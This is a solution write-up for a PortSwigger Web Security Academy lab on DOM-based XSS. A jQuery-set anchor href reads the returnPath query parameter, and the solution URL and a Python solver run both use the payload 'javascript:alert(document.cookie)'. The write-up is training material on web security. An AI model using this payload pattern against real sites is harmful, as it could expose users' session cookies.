# Lab: DOM XSS in jQuery anchor href attribute sink using location.search source

### Instructions

This lab contains a DOM-based cross-site scripting vulnerability in the submit feedback page. It uses the jQuery library's `$` selector function to find an anchor element, and changes its `href` attribute using data from `location.search`.

To solve this lab, make the "back" link alert `document.cookie`. 

### Solution

In the app there is a Submit Feedback feature and in the page source we find the following:

```js
<script>
    $(function() {
        $('#backLink').attr("href", (new URLSearchParams(window.location.search)).get('returnPath'));
    });
</script>
```

We see on the same page:

```html
 <a href="/feedback?returnPath=/feedback">Submit feedback</a><p>|</p>
```

So the feedback link looks like:

```
https://0aa400e404b9227480277695000b00d1.web-security-academy.net/feedback?returnPath=/
```

Let's update this to:

```
https://0aa400e404b9227480277695000b00d1.web-security-academy.net/feedback?returnPath=javascript:alert(document.cookie)
```

Hit enter, and then if we click  the `< back` button on the webpage we trigger an alert which marks the lab as solved.


### Python Solution

See `xss_05.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Cross-Site_Scripting/XSS_05_dom_xss_in_jquery_anchor_href_attribute_sink_using_location.search_source]
└─$ python xss_05.py https://0a7d00b303c41b8d80a43a1100f5005b.web-security-academy.net/
[*] Performing XSS in href attribute to trigger an alert
[+] Payload is: javascript:alert(document.cookie)
[+] Lab solved!
```